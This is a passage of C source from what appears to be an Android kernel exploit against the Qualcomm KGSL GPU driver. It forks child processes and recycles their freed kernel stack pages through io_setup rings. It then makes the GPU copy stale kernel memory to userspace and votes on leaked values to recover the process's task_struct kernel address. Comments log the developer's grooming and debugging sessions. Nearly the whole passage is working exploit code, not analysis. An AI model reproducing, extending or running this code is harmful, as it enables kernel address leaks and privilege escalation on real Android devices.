 * children's task VAs, which differ run to run.  A value must now win
 * by DISTINCT gated pages; the dying child's own task only ever sits on
 * its own single page. */
static void stk_valtab_add(struct stk_valtab *t, uint64_t v, int page_id) {
  for (int k = 0; k < t->n; k++) {
    if (t->vals[k] == v) {
      t->occurrences[k]++;
      if (t->last_page[k] != page_id) {
        t->pages[k]++;
        t->last_page[k] = page_id;
      }
      return;
    }
  }
  if (t->n < STK_VAL_SLOTS) {
    t->vals[t->n] = v;
    t->pages[t->n] = 1;
    t->occurrences[t->n] = 1;
    t->last_page[t->n] = page_id;
    t->n++;
  }
}

static int stk_pages_seen(const struct stk_valtab *t, uint64_t v) {
  for (int k = 0; k < t->n; k++) {
    if (t->vals[k] == v) {
      return t->pages[k];
    }
  }
  return 0;
}

uintptr_t kgsl_task_leak_main(struct kgsl_task_leak_diag *diag) {
  struct kgsl_task_leak_diag d = {0};
  int max_rounds = (int)env_hex("GHOSTLOCK_TASK_LEAK_ROUNDS", STK_LEAK_ROUNDS);
  int verbose = (int)env_flag("GHOSTLOCK_KGSL_VERBOSE", 1);
  /* Session 28 step 1: DUMP=2 = full page dump + pid-any-way scan, to
   * answer WHERE the do_notify_parent si_pid marker lives (or whether
   * the child pids are visible in some other format at all). */
  int dump_level = (int)env_hex("GHOSTLOCK_TASK_LEAK_DUMP", 0);

  pin_to_core(CORE);

  int fd = open("/dev/kgsl-3d0", O_RDWR);
  if (fd == -1) {
    d.status = 1;
    goto out;
  }
  uint32_t ctx_id;
  if (kgsl_ctx_create(fd, &ctx_id)) {
    d.status = 2;
    goto out;
  }

  struct kgsl_leak_ctx c;
  if (kgsl_leak_setup(&c, fd, ctx_id, 2048)) {
    d.status = 2;
    goto out;
  }

  struct stk_valtab tab = {0};
  int gated_pages = 0;
  pid_t wave_pids[STK_WAVE_CHILDREN];
  int n_wave_pids = 0;
  uint32_t uid32 = (uint32_t)getuid();
  uint32_t own_pid = (uint32_t)getpid();

  for (int round = 1; round <= max_rounds; round++) {
    d.rounds = round;

    long slabs_before = 0;
    read_task_slabinfo(&slabs_before);

    n_wave_pids = stk_wave_fork_children(round, wave_pids,
                                         STK_WAVE_CHILDREN);

    /* Arrival oracle + settle for the deferred stack vfree. */
    for (long waited = 0; waited <= 400;) {
      long cur = 0;
      if (read_task_slabinfo(&cur) && cur < slabs_before - 1) {
        break;
      }
      if (waited >= 400) {
        break;
      }
      usleep(8000);
      waited += 8;
    }
    usleep(30000);

    kgsl_cache_churn();

    /* Three ring reads per round: each io_setup takes the next freed
     * stack page from the PCP head, walking our wave's supply. */
    for (int ring_idx = 0; ring_idx < 3; ring_idx++) {
      void *hole = mmap(NULL, 0x1000, PROT_READ, MAP_PRIVATE | MAP_ANONYMOUS,
                        -1, 0);
      unsigned char *buf2 = mmap(NULL, 0x1000, PROT_READ,
                                 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
      if (hole == MAP_FAILED || buf2 == MAP_FAILED) {
        continue;
      }
      munmap(hole, 0x1000);

      aio_context_t aio = 0;
      if (kgsl_io_setup(32, &aio) < 0) {
        continue;
      }
      uint64_t buf2_gpu;
      if (kgsl_map(fd, (unsigned long)buf2, 0x2000, &buf2_gpu, 1) < 0) {
        kgsl_io_destroy(aio);
        munmap(buf2, 0x1000);
        continue;
      }
      int adj = ((uint64_t)aio == (uint64_t)buf2 + 0x1000) &&
                (buf2_gpu == c.cmd_gpu + 0x1000);
      if (!adj && verbose) {
        printf("[stk-leak] round %d layout off\n", round);
      }

      if (kgsl_gpu_command(fd, ctx_id, c.ib_gpuaddr, c.ib_size) && verbose) {
        printf("[stk-leak] round %d gpu_command errno=%d\n", round, errno);
      }

      /* Session 28 fix: the s27 "GPU-polling" read (memset dest to 0xAA
       * then poll dest[0]) POISONED the read -- the memset leaves DIRTY
       * user-VA cache lines over the whole dest, so the CPU read stale
       * 0xAA and any eviction stomped the GPU-written DRAM with 0xAA
       * (the s28 level-2 dump proved the pages were 100% memset
       * garbage; the "95% data survival / nz 3100-4006" of s27 was the
       * 0-AA pattern being counted as data). The dest was already
       * settled at setup time (kgsl_leak_setup's usleep(60000) lets the
       * GUP-fault zeroing write back BEFORE any GPU copy lands), so the
       * original-PoC protocol is correct: submit, let the GPU finish
       * the 8KB copy, then read -- user-VA reads miss the cache and
       * fetch exactly what the GPU wrote. NEVER CPU-write dest. */
      usleep(150000);

      uint64_t *ring_copy = c.dest + 0x1000 / 8;
      uint64_t *buf2_copy = c.dest;
      int nz_last = 0;
      int marker_found = -1;
      int candidates = 0;
      for (int half = 0; half < 2; half++) {
        uint64_t *pgw = half ? ring_copy : buf2_copy;
        for (size_t w = 0; w < 0x1000 / 8; w++) {
          uint64_t v = pgw[w];
          if (!v) {
            continue;
          }
          nz_last++;
          /* Session 28 v7 gate: OUR OWN PID.  The s28 dump
           * symbolization proved the do_notify_parent si_pid marker
           * can never survive (the final schedule-out overwrites the
           * do_notify frame region), but the freed child stacks DO
           * carry the sched trace machinery: every child's final
           * __schedule runs trace/probe sched_switch (prev=child,
           * next=the task it switches to) and the wake path
           * (default_wake_function -> try_to_wake_up(PARENT) ->
           * probe_sched_wakeup) puts the PARENT's pid in the trace
           * entries.  When the dying child's SIGCHLD wakes us, next
           * == this process and the sched_switch entry's next_pid
           * (observed at page offset 0xcd8, e.g. 0x3512) equals
           * getpid().  Gate on our own pid in either 32-bit half
           * (the other half is a prio, < 256). */
          uint32_t hi = (uint32_t)(v >> 32);
          uint32_t lo = (uint32_t)v;
          if (marker_found < 0) {
            if ((lo == own_pid && hi < 256) || (hi == own_pid && lo < 256)) {
              marker_found = (int)(w * 8 + half * 0x1000);
            }
          }
        }
      }

      if (marker_found >= 0) {
        /* Gated page -- this child switched to / was woken by OUR
         * process.  Collect page-aligned linear-map task candidates
         * from the WAKE/SWITCH frame region only:
         *   [0xa00,0xd80] = default_wake_function/try_to_wake_up/
         *   ttwu_do_wakeup/probe_sched_wakeup frames (~0xa40-0xb60)
         *   and __schedule/context_switch + sched_switch trace
         *   (~0xc00-0xd78).  The parent task pointer was observed
         *   here at 0xad0/0xb18/0xb28/0xc78/0xcf8/0xd18 (six
         *   distinct pages, s28 dump analysis).
         * Excluded by construction: the allocator/sigqueue frames
         *   below 0xa00 (zone/per-cpu constants), the child's own
         *   task+pi_lock pair above 0xd80, and non-page-aligned
         *   per-cpu interior pointers. */
        int page_id = round * 32 + ring_idx * 2;
        gated_pages++;
        for (int half = 0; half < 2; half++) {
          uint64_t *pgw = half ? ring_copy : buf2_copy;
          page_id += half;
          for (size_t si = 0;
               si < sizeof(stk_parent_slots) / sizeof(stk_parent_slots[0]);
               si++) {
            size_t w = stk_parent_slots[si] / 8;
            uint64_t v = pgw[w];
            if (!task_ptr_plausible(v)) {
              continue;
            }
            int own = 0;
            for (size_t j = 0; j < 0x1000 / 8; j++) {
              if (pgw[j] == v + 0x8dcULL || pgw[j] == v + 0x670ULL) {
                own = 1;
                break;
              }
            }
            if (own) {
              continue;
            }
            candidates++;
            stk_valtab_add(&tab, v, page_id);
          }
        }
        d.hits += candidates;
      }

      if (dump_level >= 1) {
        printf("[stk-leak] round %d ring=%d marker=%d(pidx) nz=%d cand=%d\n",
               round, ring_idx, marker_found, nz_last, candidates);
        if (marker_found >= 0) {
          int printed = 0;
          for (int half = 0; half < 2 && printed < 12; half++) {
            uint64_t *pgw = half ? ring_copy : buf2_copy;
            for (size_t w = STK_TASK_WIN_LO / 8; w * 8 <= STK_TASK_WIN_HI &&
                 w < 0x1000 / 8 && printed < 12; w++) {
              uint64_t v = pgw[w];
              if (task_ptr_plausible(v)) {
                printf("[stk-leak] gated h%d +%04zx = %016llx\n", half, w * 8,
                       (unsigned long long)v);
                printed++;
              }
            }
          }
        }
      }

      if (dump_level >= 2) {
        /* --- full dump of the stale ring page (nonzero qwords) --- */
        int nz = 0;
        for (size_t w = 0; w < 0x1000 / 8; w++)
          if (ring_copy[w])
            nz++;
        printf("[stk-d2] === round %d ring=%d nzq=%d marker=%d ===\n", round,
               ring_idx, nz, marker_found);
        int shown = 0;
        for (size_t w = 0; w < 0x1000 / 8 && shown < 270; w++) {
          uint64_t v = ring_copy[w];
          if (!v)
            continue;
          printf("[stk-d2] r%d.%d +%04zx = %016llx\n", round, ring_idx, w * 8,
                 (unsigned long long)v);
          shown++;
        }
        if (shown >= 270)
          printf("[stk-d2] r%d.%d ...dump truncated at 270 qwords\n", round,
                 ring_idx);

        /* --- every qword (BOTH pages, any 32-bit half) that carries one
         * of THIS wave's child pids in ANY format --- */
        for (int half = 0; half < 2; half++) {
          uint64_t *pgw = half ? ring_copy : buf2_copy;
          const char *tag = half ? "ring" : "buf2";
          for (size_t w = 0; w < 0x1000 / 8; w++) {
            uint64_t v = pgw[w];
            if (!v)
              continue;
            uint32_t lo = (uint32_t)v;
            uint32_t hi = (uint32_t)(v >> 32);
            for (int k = 0; k < n_wave_pids; k++) {
              uint32_t p = (uint32_t)wave_pids[k];
              if (p == 0 || (lo != p && hi != p))
                continue;
              printf("[stk-d2] pidhit %s r%d.%d +%04zx = %016llx "
                     "(pid=%d in %s half)\n",
                     tag, round, ring_idx, w * 8, (unsigned long long)v,
                     (int)p, lo == p ? "lo" : "hi");
              /* siginfo-neighbourhood: +/-4 qwords around the hit */
              for (long dqw = -4; dqw <= 4; dqw++) {
                size_t j = w + dqw;
                if (j < 0x1000 / 8 && pgw[j])
                  printf("[stk-d2]   nb %s r%d.%d +/-%ld q = %016llx\n", tag,
                         round, ring_idx, dqw, (unsigned long long)pgw[j]);
              }
              break;
            }
          }
        }

        /* --- reverse-order uid qwords too (pid<<32|uid format) --- */
        for (size_t w = 0; w < 0x1000 / 8; w++) {
          uint64_t v = ring_copy[w];
          uint32_t lo = (uint32_t)v;
          uint32_t hi = (uint32_t)(v >> 32);
          if (lo == uid32 && hi != 0 && hi < 100000) {
            for (int k = 0; k < n_wave_pids; k++) {
              if ((uint32_t)wave_pids[k] == hi) {
                printf("[stk-d2] rev-uidqw r%d.%d +%04zx = %08x:%08x "
                       "(pid=%d in hi half)\n",
                       round, ring_idx, w * 8, hi, lo, (int)hi);
                break;
              }
            }
          }
        }
      }

      kgsl_unmap(fd, buf2_gpu);
    }
  }

  /* Session 28: vote by DISTINCT gated pages (see stk_valtab_add). The
   * parent task is the only value that can appear on many different
   * gated pages; a dying child's own task never leaves its own page. */
  int min_pages = (int)env_hex("GHOSTLOCK_TASK_LEAK_MINPAGES", 2);
  if (verbose) {
    printf("[stk-leak] gated_pages=%d values(pg:occ): ", gated_pages);
    for (int k = 0; k < tab.n; k++) {
      if (tab.pages[k] >= 1) {
        printf("%016llx(%d:%d) ", (unsigned long long)tab.vals[k],
               tab.pages[k], tab.occurrences[k]);
      }
    }
    printf("\n");
  }
  uint64_t best = 0;
  int best_votes = 0;
  for (int k = 0; k < tab.n; k++) {
    if (tab.pages[k] < min_pages) {
      continue;
    }
    if (tab.pages[k] > best_votes) {
      best_votes = tab.pages[k];
      best = tab.vals[k];
    }
  }
  if (!best && min_pages <= 1) {
    /* fallback (min_pages=1 only): best single-page value by raw
     * occurrences, flagged with votes=1 so the caller sees the weaker
     * agreement. */
    int best_occ = 0;
    for (int k = 0; k < tab.n; k++) {
      if (tab.pages[k] >= 1 && tab.occurrences[k] > best_occ) {
        best_occ = tab.occurrences[k];
        best = tab.vals[k];
      }
    }
    if (best)
      best_votes = 1;
  }
  if (best) {
    d.agree = best_votes;
    d.parent = best; /* ghost main task_struct VA */
    d.status = 0;
    if (verbose) {
      printf("[stk-leak] GHOST TASK %016llx (distinct_pages=%d, "
             "gated_pages=%d)\n",
             (unsigned long long)best, best_votes, gated_pages);
    }
  } else {
    d.status = 3;
    if (verbose) {
      printf("[stk-leak] no marker-gated candidate\n");
    }
  }

out:
  if (diag) {
    *diag = d;
  }
  return (uintptr_t)d.parent;
}
